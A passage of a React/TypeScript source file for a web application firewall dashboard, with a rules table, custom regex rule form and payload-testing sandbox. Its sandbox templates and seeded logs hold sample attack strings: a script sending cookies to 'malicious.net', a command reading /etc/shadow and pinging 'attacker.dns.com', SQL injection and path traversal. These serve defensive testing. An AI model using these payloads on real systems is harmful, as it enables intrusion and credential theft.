import { useState, useEffect, FormEvent } from "react";
import { 
  Shield, 
  ShieldCheck, 
  ShieldAlert, 
  Power, 
  Terminal, 
  Sliders, 
  AlertTriangle, 
  CheckCircle, 
  RefreshCw, 
  Plus, 
  Info, 
  Lock, 
  Check, 
  Flame, 
  Sparkles,
  HelpCircle,
  Fingerprint
} from "lucide-react";

interface WafRule {
  id: string;
  name: string;
  pattern: string;
  enabled: boolean;
  severity: "Critical" | "High" | "Medium" | "Low";
  category: string;
  blocked: number;
  description: string;
}

interface WafConfig {
  enabled: boolean;
  mode: "blocking" | "detection";
  rules: WafRule[];
  stats: {
    scanned: number;
    blocked: number;
  };
}

interface SandboxLog {
  timestamp: string;
  ip: string;
  payload: string;
  ruleId?: string;
  ruleName?: string;
  action: "Allowed" | "Blocked" | "Flagged" | "Allowed (WAF Off)";
  severity: string;
}

export default function WafDashboardView() {
  const [config, setConfig] = useState<WafConfig | null>(null);
  const [loading, setLoading] = useState<boolean>(true);
  const [refreshing, setRefreshing] = useState<boolean>(false);
  
  // Custom rule form state
  const [showAddRule, setShowAddRule] = useState<boolean>(false);
  const [newRuleName, setNewRuleName] = useState<string>("");
  const [newRulePattern, setNewRulePattern] = useState<string>("");
  const [newRuleSeverity, setNewRuleSeverity] = useState<"Critical" | "High" | "Medium" | "Low">("Medium");
  const [newRuleCategory, setNewRuleCategory] = useState<string>("OWASP-Top-10");
  const [newRuleDescription, setNewRuleDescription] = useState<string>("");
  const [formError, setFormError] = useState<string | null>(null);
  const [formSuccess, setFormSuccess] = useState<string | null>(null);

  // Sandbox simulation state
  const [sandboxPayload, setSandboxPayload] = useState<string>("");
  const [sandboxIp, setSandboxIp] = useState<string>("198.51.100.42");
  const [sandboxAgent, setSandboxAgent] = useState<string>("Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0");
  const [simulating, setSimulating] = useState<boolean>(false);
  const [simulationResult, setSimulationResult] = useState<{
    blocked: boolean;
    flagged: boolean;
    message: string;
    rule?: WafRule;
    log?: SandboxLog;
  } | null>(null);
  
  // Local log history for the user session
  const [sandboxLogs, setSandboxLogs] = useState<SandboxLog[]>([
    {
      timestamp: new Date(Date.now() - 300000).toLocaleTimeString(),
      ip: "185.234.216.34",
      payload: "SELECT * FROM administrators WHERE '1'='1",
      ruleId: "WAF-1001",
      ruleName: "SQL Injection Protection",
      action: "Blocked",
      severity: "Critical"
    },
    {
      timestamp: new Date(Date.now() - 120000).toLocaleTimeString(),
      ip: "45.77.32.11",
      payload: "<script>alert(document.cookie)</script>",
      ruleId: "WAF-1002",
      ruleName: "XSS Protection",
      action: "Blocked",
      severity: "High"
    },
    {
      timestamp: new Date(Date.now() - 45000).toLocaleTimeString(),
      ip: "192.168.1.15",
      payload: "{\"userId\": 401, \"action\": \"get_profile\"}",
      action: "Allowed",
      severity: "Safe"
    }
  ]);

  const fetchWafConfig = async (silent = false) => {
    if (!silent) setLoading(true);
    try {
      const res = await fetch("/api/waf/config");
      const data = await res.json();
      setConfig(data);
    } catch (e) {
      console.error("Failed to fetch WAF configuration", e);
    } finally {
      setLoading(false);
      setRefreshing(false);
    }
  };

  useEffect(() => {
    fetchWafConfig();

    // Set up polling interval to fetch telemetry metrics
    const interval = setInterval(() => {
      fetchWafConfig(true);
    }, 2000);

    return () => clearInterval(interval);
  }, []);

  const handleToggleWaf = async () => {
    if (!config) return;
    const updatedEnabled = !config.enabled;
    try {
      const res = await fetch("/api/waf/config", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ enabled: updatedEnabled, mode: config.mode })
      });
      const data = await res.json();
      if (data.success) {
        setConfig(prev => prev ? { ...prev, enabled: updatedEnabled } : null);
      }
    } catch (err) {
      console.error(err);
    }
  };

  const handleModeChange = async (newMode: "blocking" | "detection") => {
    if (!config) return;
    try {
      const res = await fetch("/api/waf/config", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ enabled: config.enabled, mode: newMode })
      });
      const data = await res.json();
      if (data.success) {
        setConfig(prev => prev ? { ...prev, mode: newMode } : null);
      }
    } catch (err) {
      console.error(err);
    }
  };

  const handleToggleRule = async (ruleId: string, currentEnabled: boolean) => {
    try {
      const res = await fetch("/api/waf/rules/toggle", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ id: ruleId, enabled: !currentEnabled })
      });
      const data = await res.json();
      if (data.success) {
        setConfig(prev => {
          if (!prev) return null;
          const updatedRules = prev.rules.map(r => r.id === ruleId ? { ...r, enabled: !currentEnabled } : r);
          return { ...prev, rules: updatedRules };
        });
      }
    } catch (err) {
      console.error(err);
    }
  };

  const handleAddRule = async (e: FormEvent) => {
    e.preventDefault();
    setFormError(null);
    setFormSuccess(null);

    if (!newRuleName.trim() || !newRulePattern.trim()) {
      setFormError("Rule Name and Regular Expression pattern are required.");
      return;
    }

    try {
      // Validate pattern regex compiles
      new RegExp(newRulePattern);
    } catch (err) {
      setFormError("Invalid regular expression pattern. Please verify your regex syntax.");
      return;
    }

    try {
      const res = await fetch("/api/waf/rules/add", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          name: newRuleName,
          pattern: newRulePattern,
          severity: newRuleSeverity,
          category: newRuleCategory,
          description: newRuleDescription
        })
      });
      const data = await res.json();
      if (res.ok && data.success) {
        setFormSuccess(`Rule ${data.rule.id} deployed successfully!`);
        setNewRuleName("");
        setNewRulePattern("");
        setNewRuleDescription("");
        fetchWafConfig(true);
        setTimeout(() => {
          setShowAddRule(false);
          setFormSuccess(null);
        }, 1500);
      } else {
        setFormError(data.error || "Failed to deploy custom signature.");
      }
    } catch (err) {
      setFormError("Server error. Failed to communicate with rule deployment gateway.");
    }
  };

  const handleRunSandbox = async () => {
    if (!sandboxPayload.trim()) return;
    setSimulating(true);
    setSimulationResult(null);

    try {
      const res = await fetch("/api/waf/simulate", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          payload: sandboxPayload,
          clientIp: sandboxIp,
          userAgent: sandboxAgent
        })
      });
      
      const data = await res.json();
      if (res.ok && data.success) {
        setSimulationResult(data);
        if (data.log) {
          setSandboxLogs(prev => [data.log, ...prev].slice(0, 30));
        }
        fetchWafConfig(true);
      }
    } catch (err) {
      console.error("Simulation failed", err);
    } finally {
      setSimulating(false);
    }
  };

  const fillTemplate = (type: string) => {
    switch (type) {
      case "sqli":
        setSandboxPayload("SELECT * FROM users WHERE username = 'admin' UNION SELECT password, salt FROM administrators --");
        setSandboxIp("185.234.216.34");
        setSandboxAgent("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)");
        break;
      case "xss":
        setSandboxPayload("<script>const ex = document.cookie; new Image().src='http://malicious.net/log?c='+btoa(ex);</script>");
        setSandboxIp("103.216.215.109");
        setSandboxAgent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36");
        break;
      case "lfi":
        setSandboxPayload("../../../../etc/passwd");
        setSandboxIp("45.77.32.11");
        setSandboxAgent("curl/7.68.0");
        break;
      case "cmd":
        setSandboxPayload("; cat /etc/shadow | grep admin && ping -c 5 attacker.dns.com");
        setSandboxIp("89.248.165.24");
        setSandboxAgent("python-requests/2.25.1");
        break;
      case "scanner":
        setSandboxPayload("GET /api/v1/auth/login");
        setSandboxIp("89.248.165.24");
        setSandboxAgent("Mozilla/5.0 (compatible; ShodanBot/1.0; +https://www.shodan.io/)");
        break;
      case "safe":
        setSandboxPayload('{"id": 1052, "action": "checkout_cart", "coupon": "SUMMER50", "currency": "USD"}');
        setSandboxIp("172.56.21.89");
        setSandboxAgent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36");
        break;
      default:
        break;
    }
  };

  if (loading && !config) {
    return (
      <div className="flex flex-col items-center justify-center py-20 text-gray-400 space-y-4">
        <RefreshCw className="w-8 h-8 text-brand-blue animate-spin" />
        <span className="font-mono text-xs">Initializing WAF Security Engine state...</span>
      </div>
    );
  }

  const activeRulesCount = config?.rules.filter(r => r.enabled).length || 0;
  const totalRulesCount = config?.rules.length || 0;
  const blockRate = config && config.stats.scanned > 0 
    ? ((config.stats.blocked / config.stats.scanned) * 100).toFixed(2)
    : "0.00";

  return (
    <div className="space-y-6" id="waf-dashboard-container">
      {/* Top Controller Header Card */}
      <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 shadow-lg flex flex-col md:flex-row items-start md:items-center justify-between gap-6">
        <div>
          <div className="flex items-center gap-2.5 mb-1.5">
            <div className={`p-1.5 rounded-lg ${config?.enabled ? "bg-brand-blue/15 text-brand-blue" : "bg-gray-500/10 text-gray-500"}`}>
              <Shield className="w-5 h-5 animate-pulse" />
            </div>
            <h1 className="text-base font-display font-bold text-gray-100 tracking-wide">
              Web Application Firewall (WAF)
            </h1>
            <span className={`px-2 py-0.5 rounded text-[10px] font-mono font-bold border ${
              config?.enabled 
                ? "bg-green-500/10 text-green-400 border-green-500/20 animate-pulse" 
                : "bg-red-500/10 text-red-400 border-red-500/20"
            }`}>
              {config?.enabled ? "Shield Active" : "Shield Disabled"}
            </span>
          </div>
          <p className="text-xs text-gray-400 max-w-2xl">
            OWASP Top 10 web exploits filtering, customizable regex rules engine, real-time telemetry scans, and safe sandbox requests payload evaluator.
          </p>
        </div>

        {/* Global Controls */}
        <div className="flex flex-wrap items-center gap-4">
          {/* Active Mode selector */}
          {config?.enabled && (
            <div className="flex items-center bg-cyber-dark/80 rounded-lg p-1 border border-cyber-border/80">
              <button
                onClick={() => handleModeChange("blocking")}
                className={`px-3 py-1.5 rounded text-[10px] font-mono font-bold transition-all ${
                  config.mode === "blocking"
                    ? "bg-brand-blue text-white shadow-md shadow-brand-blue/20"
                    : "text-gray-400 hover:text-white"
                }`}
                title="Automatically block matching exploit request payloads and return 403 Forbidden"
              >
                BLOCKING
              </button>
              <button
                onClick={() => handleModeChange("detection")}
                className={`px-3 py-1.5 rounded text-[10px] font-mono font-bold transition-all ${
                  config.mode === "detection"
                    ? "bg-amber-500/20 text-amber-400 border border-amber-500/30"
                    : "text-gray-400 hover:text-white"
                }`}
                title="Inspect and log exploit signatures in alerts, but allow request transmission"
              >
                DETECTION ONLY
              </button>
            </div>
          )}

          {/* Toggle WAF Power Switch */}
          <button
            onClick={handleToggleWaf}
            className={`px-4 py-2 rounded-lg text-xs font-mono font-bold flex items-center gap-2 transition cursor-pointer border ${
              config?.enabled
                ? "bg-green-500/15 text-green-400 border-green-500/30 hover:bg-green-500 hover:text-white"
                : "bg-gray-500/15 text-gray-400 border-gray-500/30 hover:bg-gray-500 hover:text-white"
            }`}
          >
            <Power className="w-4 h-4" />
            <span>{config?.enabled ? "Disable Firewall" : "Enable Firewall"}</span>
          </button>

          {/* Manual sync */}
          <button
            onClick={() => { setRefreshing(true); fetchWafConfig(); }}
            disabled={refreshing}
            className="p-2 bg-cyber-dark hover:bg-cyber-border/40 border border-cyber-border rounded-lg text-gray-400 hover:text-white transition cursor-pointer disabled:opacity-50"
            title="Force refresh state from gateway"
          >
            <RefreshCw className={`w-4 h-4 ${refreshing ? "animate-spin" : ""}`} />
          </button>
        </div>
      </div>

      {/* Metrics Grid */}
      <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4" id="waf-metrics-grid">
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg relative overflow-hidden">
          <div className="absolute right-0 top-0 h-full w-1/3 bg-gradient-to-l from-brand-blue/5 to-transparent pointer-events-none"></div>
          <div className="flex justify-between items-start mb-2">
            <span className="text-[10px] uppercase tracking-wider font-display font-semibold text-gray-500">
              Scanned Requests
            </span>
            <ShieldCheck className="w-4 h-4 text-brand-blue" />
          </div>
          <div className="font-mono text-2xl font-bold text-gray-100 mb-1">
            {config?.stats.scanned.toLocaleString()}
          </div>
          <p className="text-[10px] text-gray-500 flex items-center gap-1">
            <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-pulse"></span>
            Real-time ingress traffic monitoring
          </p>
        </div>

        <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg relative overflow-hidden">
          <div className="absolute right-0 top-0 h-full w-1/3 bg-gradient-to-l from-red-500/5 to-transparent pointer-events-none"></div>
          <div className="flex justify-between items-start mb-2">
            <span className="text-[10px] uppercase tracking-wider font-display font-semibold text-gray-500">
              Blocked Threats
            </span>
            <ShieldAlert className="w-4 h-4 text-red-500" />
          </div>
          <div className="font-mono text-2xl font-bold text-red-400 mb-1">
            {config?.stats.blocked.toLocaleString()}
          </div>
          <p className="text-[10px] text-gray-500">
            Filtered payloads matching rules signatures
          </p>
        </div>

        <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg relative overflow-hidden">
          <div className="absolute right-0 top-0 h-full w-1/3 bg-gradient-to-l from-amber-500/5 to-transparent pointer-events-none"></div>
          <div className="flex justify-between items-start mb-2">
            <span className="text-[10px] uppercase tracking-wider font-display font-semibold text-gray-500">
              Threat Block Rate
            </span>
            <Sliders className="w-4 h-4 text-amber-500" />
          </div>
          <div className="font-mono text-2xl font-bold text-gray-100 mb-1">
            {blockRate}%
          </div>
          <p className="text-[10px] text-gray-500">
            Malicious-to-legitimate packets ratio
          </p>
        </div>

        <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg relative overflow-hidden">
          <div className="absolute right-0 top-0 h-full w-1/3 bg-gradient-to-l from-green-500/5 to-transparent pointer-events-none"></div>
          <div className="flex justify-between items-start mb-2">
            <span className="text-[10px] uppercase tracking-wider font-display font-semibold text-gray-500">
              Signature Registry
            </span>
            <Fingerprint className="w-4 h-4 text-green-500" />
          </div>
          <div className="font-mono text-2xl font-bold text-gray-100 mb-1">
            {activeRulesCount} / {totalRulesCount}
          </div>
          <p className="text-[10px] text-gray-500">
            Active patterns protection rules
          </p>
        </div>
      </div>

      {/* Main Grid: Left: Rules Registry, Right: Simulator Sandbox */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-6">
        
        {/* Rules Registry Section (Left 7 Columns) */}
        <div className="xl:col-span-7 space-y-6">
          <div className="bg-cyber-card border border-cyber-border rounded-xl shadow-lg overflow-hidden">
            <div className="p-5 border-b border-cyber-border flex justify-between items-center bg-cyber-dark/40">
              <div>
                <h2 className="text-xs uppercase tracking-wider font-display font-bold text-gray-300">
                  WAF Signature & Rules Registry
                </h2>
                <p className="text-[10px] text-gray-500 mt-0.5">
                  Configure filtering signatures, track triggered hits, and toggle compliance vectors.
                </p>
              </div>

              <button
                onClick={() => setShowAddRule(!showAddRule)}
                className="px-2.5 py-1.5 bg-brand-blue hover:bg-brand-blue/80 text-white rounded text-[10px] font-mono font-semibold flex items-center gap-1.5 cursor-pointer transition"
              >
                <Plus className="w-3.5 h-3.5" />
                <span>Deploy Rule</span>
              </button>
            </div>

            {/* Deploy custom rule form */}
            {showAddRule && (
              <form onSubmit={handleAddRule} className="p-5 border-b border-cyber-border bg-cyber-dark/20 space-y-4">
                <div className="flex items-center gap-1.5 text-brand-blue text-xs font-mono font-bold uppercase mb-1">
                  <Sparkles className="w-4 h-4 text-brand-blue" />
                  <span>Deploy Custom Security Rule</span>
                </div>

                {formError && (
                  <div className="p-3 bg-red-500/10 border border-red-500/20 rounded text-red-400 text-xs font-sans">
                    {formError}
                  </div>
                )}

                {formSuccess && (
                  <div className="p-3 bg-green-500/10 border border-green-500/20 rounded text-green-400 text-xs font-sans">
                    {formSuccess}
                  </div>
                )}

                <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                  <div className="space-y-1">
                    <label className="text-[10px] font-mono text-gray-500 block">Rule Name</label>
                    <input
                      type="text"
                      value={newRuleName}
                      onChange={(e) => setNewRuleName(e.target.value)}
                      placeholder="e.g., Block Log4j Payload"
                      className="w-full bg-cyber-dark border border-cyber-border rounded px-3 py-1.5 text-xs text-gray-200 focus:outline-none focus:border-brand-blue"
                    />
                  </div>

                  <div className="space-y-1">
                    <label className="text-[10px] font-mono text-gray-500 block">Classification Category</label>
                    <select
                      value={newRuleCategory}
                      onChange={(e) => setNewRuleCategory(e.target.value)}
                      className="w-full bg-cyber-dark border border-cyber-border rounded px-3 py-1.5 text-xs text-gray-300 focus:outline-none focus:border-brand-blue"
                    >
                      <option value="OWASP-Top-10">OWASP-Top-10</option>
                      <option value="Bot-Mitigation">Bot-Mitigation</option>
                      <option value="Information-Disclosure">Information-Disclosure</option>
                      <option value="Scanner-Protection">Scanner-Protection</option>
                      <option value="Zero-Day-Mitigation">Zero-Day-Mitigation</option>
                    </select>
                  </div>
                </div>

                <div className="space-y-1">
                  <label className="text-[10px] font-mono text-gray-500 block flex items-center justify-between">
                    <span>Target Matching Regular Expression (Pattern)</span>
                    <span className="text-[9px] text-amber-500 lowercase">Regex syntax required</span>
                  </label>
                  <input
                    type="text"
                    value={newRulePattern}
                    onChange={(e) => setNewRulePattern(e.target.value)}
                    placeholder="e.g., (\$\{[jndi:|JNDI:])"
                    className="w-full bg-cyber-dark border border-cyber-border rounded px-3 py-1.5 text-xs text-gray-200 font-mono focus:outline-none focus:border-brand-blue"
                  />
                </div>

                <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                  <div className="space-y-1">
                    <label className="text-[10px] font-mono text-gray-500 block">Severity Rating</label>
                    <div className="flex gap-2">
                      {(["Critical", "High", "Medium", "Low"] as const).map((sev) => (
                        <button
                          key={sev}
                          type="button"
                          onClick={() => setNewRuleSeverity(sev)}
                          className={`flex-1 py-1 rounded text-[10px] font-mono font-bold border transition ${
                            newRuleSeverity === sev
                              ? sev === "Critical" ? "bg-red-500/20 text-red-400 border-red-500/40"
                                : sev === "High" ? "bg-amber-500/20 text-amber-400 border-amber-500/40"
                                : sev === "Medium" ? "bg-blue-500/20 text-blue-400 border-blue-500/40"
                                : "bg-gray-500/20 text-gray-400 border-gray-500/40"
                              : "bg-cyber-dark text-gray-500 border-cyber-border hover:text-white"
                          }`}
                        >
                          {sev}
                        </button>
                      ))}
                    </div>
                  </div>

                  <div className="space-y-1">
                    <label className="text-[10px] font-mono text-gray-500 block">Description / Mitigation Directive</label>
                    <input
                      type="text"
                      value={newRuleDescription}
                      onChange={(e) => setNewRuleDescription(e.target.value)}
                      placeholder="e.g., Blocks hazardous LDAP/RMI injection lookups."
                      className="w-full bg-cyber-dark border border-cyber-border rounded px-3 py-1.5 text-xs text-gray-200 focus:outline-none focus:border-brand-blue"
                    />
                  </div>
                </div>

                <div className="flex justify-end gap-3 pt-2">
                  <button
                    type="button"
                    onClick={() => setShowAddRule(false)}
                    className="px-3 py-1.5 border border-cyber-border text-gray-400 hover:text-white rounded text-[10px] font-mono transition cursor-pointer"
                  >
                    Cancel
                  </button>
                  <button
                    type="submit"
                    className="px-4 py-1.5 bg-brand-blue hover:bg-brand-blue/85 text-white rounded text-[10px] font-mono font-bold transition cursor-pointer"
                  >
                    Deploy Signature
                  </button>
                </div>
              </form>
            )}

            {/* Rules Table */}
            <div className="overflow-x-auto">
              <table className="w-full text-left border-collapse">
                <thead>
                  <tr className="border-b border-cyber-border/80 text-[10px] uppercase font-mono tracking-wider text-gray-500 bg-cyber-dark/10">
                    <th className="py-3 px-4">Rule Signature</th>
                    <th className="py-3 px-4">Regex Signature Pattern</th>
                    <th className="py-3 px-4 text-center">Severity</th>
                    <th className="py-3 px-4 text-right">Hits blocked</th>
                    <th className="py-3 px-4 text-center">Status</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-cyber-border/40 text-xs text-gray-300">
                  {config?.rules.map((rule) => {
                    const isCritical = rule.severity === "Critical";
                    const isHigh = rule.severity === "High";
                    const isMedium = rule.severity === "Medium";
                    
                    return (
                      <tr key={rule.id} className="hover:bg-cyber-dark/30 transition">
                        <td className="py-3.5 px-4">
                          <div className="font-sans font-bold text-gray-200">{rule.name}</div>
                          <div className="flex items-center gap-1.5 mt-0.5">
                            <span className="text-[9px] font-mono text-brand-blue bg-brand-blue/5 border border-brand-blue/10 px-1 rounded">
                              {rule.id}
                            </span>
                            <span className="text-[9px] text-gray-500 font-mono">
                              {rule.category}
                            </span>
                          </div>
                        </td>
                        <td className="py-3.5 px-4 font-mono text-[10px] text-gray-400 max-w-[180px] truncate" title={rule.pattern}>
                          <code>{rule.pattern}</code>
                        </td>
                        <td className="py-3.5 px-4 text-center">
                          <span className={`text-[8px] px-1.5 py-0.5 rounded font-mono font-bold uppercase ${
                            isCritical ? "bg-red-500/10 text-red-400 border border-red-500/20" :
                            isHigh ? "bg-amber-500/10 text-amber-400 border border-amber-500/20" :
                            isMedium ? "bg-blue-500/10 text-blue-400 border-blue-500/20" :
                            "bg-gray-500/10 text-gray-400 border-gray-500/20"
                          }`}>
                            {rule.severity}
                          </span>
                        </td>
                        <td className="py-3.5 px-4 text-right font-mono font-bold text-red-400 text-[11px]">
                          {rule.blocked.toLocaleString()}
                        </td>
                        <td className="py-3.5 px-4 text-center">
                          <button
                            type="button"
                            onClick={() => handleToggleRule(rule.id, rule.enabled)}
                            className={`w-10 h-5 rounded-full p-0.5 transition-colors relative focus:outline-none cursor-pointer ${
                              rule.enabled ? "bg-brand-blue" : "bg-cyber-dark border border-cyber-border"
                            }`}
                            title={rule.enabled ? "Disable Rule" : "Enable Rule"}
                          >
                            <span className={`w-3.5 h-3.5 rounded-full bg-white block shadow-md transition-transform transform ${
                              rule.enabled ? "translate-x-5" : "translate-x-0"
                            }`}></span>
                          </button>
                        </td>
                      </tr>
                    );
                  })}
                  
                  {!config?.rules.length && (
                    <tr>
                      <td colSpan={5} className="py-10 text-center font-mono text-xs text-gray-500">
                        No active rule signatures loaded in memory.
                      </td>
                    </tr>
                  )}
                </tbody>
              </table>
            </div>
          </div>

          {/* Quick Technical Architecture Reference Card */}
          <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg flex items-start gap-4">
            <div className="p-2 bg-brand-blue/15 text-brand-blue rounded-lg">
              <Info className="w-5 h-5" />
            </div>
            <div className="space-y-1">
              <h3 className="text-xs font-display font-bold text-gray-200 uppercase tracking-wider">
                Edge WAF Pipeline Architecture
              </h3>
              <p className="text-[11px] text-gray-400 leading-relaxed">
                Our application implements an in-memory high-throughput regex router that intercepts inbound HTTP traffic payloads before Express parameters serialization. In <strong>Blocking</strong> mode, matches immediately emit a 403 Forbidden payload, log the attack signature, raise compliance flags, and dynamically update real-time threat intelligence maps.
              </p>
            </div>
          </div>
        </div>

        {/* Sandbox Simulation Terminal (Right 5 Columns) */}
        <div className="xl:col-span-5 space-y-6" id="waf-sandbox-pane">
          <div className="bg-cyber-card border border-cyber-border rounded-xl shadow-lg flex flex-col h-full overflow-hidden">
            <div className="p-5 border-b border-cyber-border bg-cyber-dark/40 flex items-center justify-between">
              <div>
                <div className="flex items-center gap-1.5">
                  <Terminal className="w-4 h-4 text-brand-blue" />
                  <h2 className="text-xs uppercase tracking-wider font-display font-bold text-gray-300">
                    WAF Threat Sandbox & Simulator
                  </h2>
                </div>
                <p className="text-[10px] text-gray-500 mt-0.5">
                  Inject and evaluate custom HTTP payloads to test live regular expression filtering.
                </p>
              </div>
            </div>

            {/* Template shortcuts */}
            <div className="p-4 border-b border-cyber-border bg-cyber-dark/20">
              <div className="text-[10px] font-mono text-gray-500 mb-2 uppercase font-bold flex items-center gap-1">
                <span>Select Payload Exploit Templates</span>
                <span className="text-[8px] px-1 bg-brand-blue/10 text-brand-blue rounded lowercase">Instant filling</span>
              </div>
              <div className="flex flex-wrap gap-2">
                <button
                  type="button"
                  onClick={() => fillTemplate("sqli")}
                  className="px-2 py-1 bg-cyber-dark hover:bg-red-500/10 border border-cyber-border hover:border-red-500/30 text-gray-300 hover:text-red-400 font-mono text-[9px] rounded transition cursor-pointer"
                >
                  SQL Injection
                </button>
                <button
                  type="button"
                  onClick={() => fillTemplate("xss")}
                  className="px-2 py-1 bg-cyber-dark hover:bg-amber-500/10 border border-cyber-border hover:border-amber-500/30 text-gray-300 hover:text-amber-400 font-mono text-[9px] rounded transition cursor-pointer"
                >
                  XSS Scripting
                </button>
                <button
                  type="button"
                  onClick={() => fillTemplate("lfi")}
                  className="px-2 py-1 bg-cyber-dark hover:bg-yellow-500/10 border border-cyber-border hover:border-yellow-500/30 text-gray-300 hover:text-yellow-400 font-mono text-[9px] rounded transition cursor-pointer"
                >
                  Path Traversal
                </button>
                <button
                  type="button"
                  onClick={() => fillTemplate("cmd")}
                  className="px-2 py-1 bg-cyber-dark hover:bg-orange-500/10 border border-cyber-border hover:border-orange-500/30 text-gray-300 hover:text-orange-400 font-mono text-[9px] rounded transition cursor-pointer"
                >
                  Command Chaining
                </button>
                <button
                  type="button"
                  onClick={() => fillTemplate("scanner")}
                  className="px-2 py-1 bg-cyber-dark hover:bg-blue-500/10 border border-cyber-border hover:border-blue-500/30 text-gray-300 hover:text-brand-blue font-mono text-[9px] rounded transition cursor-pointer"
                >
                  Bot Scanner
                </button>
                <button
                  type="button"
                  onClick={() => fillTemplate("safe")}
                  className="px-2 py-1 bg-cyber-dark hover:bg-green-500/10 border border-cyber-border hover:border-green-500/30 text-gray-300 hover:text-green-400 font-mono text-[9px] rounded transition cursor-pointer"
                >
                  Safe JSON API
                </button>
              </div>
            </div>

            {/* Form Fields */}
            <div className="p-5 space-y-4 flex-1">
              
              <div className="grid grid-cols-2 gap-4">
                <div className="space-y-1">
                  <label className="text-[9px] font-mono text-gray-500 uppercase font-semibold">Simulated Source IP</label>
                  <input
                    type="text"
                    value={sandboxIp}
                    onChange={(e) => setSandboxIp(e.target.value)}
                    placeholder="e.g., 185.234.216.34"
                    className="w-full bg-cyber-dark border border-cyber-border rounded px-3 py-1.5 font-mono text-xs text-gray-300 focus:outline-none focus:border-brand-blue"
                  />
                </div>

                <div className="space-y-1">
                  <label className="text-[9px] font-mono text-gray-500 uppercase font-semibold">Client User Agent</label>
                  <input
                    type="text"
                    value={sandboxAgent}
                    onChange={(e) => setSandboxAgent(e.target.value)}
                    placeholder="e.g., Nikto/v2.1"
                    className="w-full bg-cyber-dark border border-cyber-border rounded px-3 py-1.5 font-mono text-xs text-gray-300 focus:outline-none focus:border-brand-blue"
                  />
                </div>
              </div>

              <div className="space-y-1">
                <label className="text-[9px] font-mono text-gray-500 uppercase font-semibold block flex items-center justify-between">
                  <span>Inbound HTTP Payload Data</span>
                  <span className="text-[8px] text-gray-500 lowercase">Query params / POST body / URL string</span>
                </label>
                <textarea
                  value={sandboxPayload}
                  onChange={(e) => setSandboxPayload(e.target.value)}
                  placeholder="Enter custom HTTP query string or json payload to trigger filtering rules..."
                  rows={4}
                  className="w-full bg-cyber-dark border border-cyber-border rounded p-3 font-mono text-xs text-gray-200 focus:outline-none focus:border-brand-blue resize-none"
                />
              </div>

              <button
                type="button"
                onClick={handleRunSandbox}
                disabled={simulating || !sandboxPayload.trim()}
                className="w-full py-2 bg-brand-blue hover:bg-brand-blue/90 disabled:bg-cyber-border disabled:text-gray-500 text-white rounded font-mono font-bold text-xs uppercase tracking-wider flex items-center justify-center gap-2 cursor-pointer transition"
              >
                {simulating ? (
                  <>
                    <RefreshCw className="w-4 h-4 animate-spin" />
                    <span>Analyzing Payload...</span>
                  </>
                ) : (
                  <>
                    <Terminal className="w-4 h-4" />
                    <span>Execute Sandbox Evaluation</span>
                  </>
                )}
              </button>

              {/* Console Results Drawer */}
              {simulationResult && (
                <div className={`p-4 border rounded-lg animate-fade-in ${
                  simulationResult.blocked 
                    ? "bg-red-500/10 border-red-500/30 text-red-200" 
                    : simulationResult.flagged 
                      ? "bg-amber-500/10 border-amber-500/30 text-amber-200"
                      : "bg-green-500/10 border-green-500/30 text-green-200"
                }`}>
                  <div className="flex items-start gap-3">
                    <div className="pt-0.5">
                      {simulationResult.blocked ? (
                        <ShieldAlert className="w-5 h-5 text-red-500 animate-bounce" />
                      ) : simulationResult.flagged ? (
                        <AlertTriangle className="w-5 h-5 text-amber-500 animate-pulse" />
                      ) : (
                        <ShieldCheck className="w-5 h-5 text-green-500" />
                      )}
                    </div>
                    <div className="space-y-2 flex-1">
                      <div className="font-mono text-xs font-bold uppercase flex items-center justify-between">
                        <span>
                          {simulationResult.blocked 
                            ? "CRITICAL RULE BLOCK" 
                            : simulationResult.flagged 
                              ? "EXPLOIT DETECTION FLAG" 
                              : "CLEAN TRANSIT ALLOWED"}
                        </span>
                        <span className="text-[9px] text-gray-500 font-mono normal-case">
                          {simulationResult.log?.timestamp}
                        </span>
                      </div>

                      <p className="text-xs font-sans leading-relaxed text-gray-300">
                        {simulationResult.message}
                      </p>

                      {simulationResult.rule && (
                        <div className="p-2.5 bg-cyber-dark/80 rounded border border-cyber-border/60 text-[11px] font-mono text-gray-400 space-y-1">
                          <div className="text-gray-200 font-bold">
                            Signature Ref: <span className="text-brand-blue">{simulationResult.rule.id} ({simulationResult.rule.name})</span>
                          </div>
                          <div>Regex pattern: <code className="text-amber-500 bg-amber-500/5 px-1 rounded">{simulationResult.rule.pattern}</code></div>
                          <div>Classification: <span className="text-gray-300 font-semibold">{simulationResult.rule.category}</span></div>
                          <div className="text-[10px] text-gray-500 mt-1 italic">
                            Mitigation suggestion: Review log traces from IP {sandboxIp} immediately.
                          </div>
                        </div>
                      )}
                    </div>
                  </div>
                </div>
              )}
            </div>

            {/* Live Logs History Stream */}
            <div className="p-4 border-t border-cyber-border bg-cyber-dark/30">
              <div className="text-[9px] font-mono text-gray-500 uppercase font-semibold mb-2.5">
                Simulation History Feed
              </div>
              <div className="space-y-1.5 max-h-[140px] overflow-y-auto">
                {sandboxLogs.map((log, index) => {
                  const isBlocked = log.action === "Blocked";
                  const isFlagged = log.action === "Flagged";
                  return (
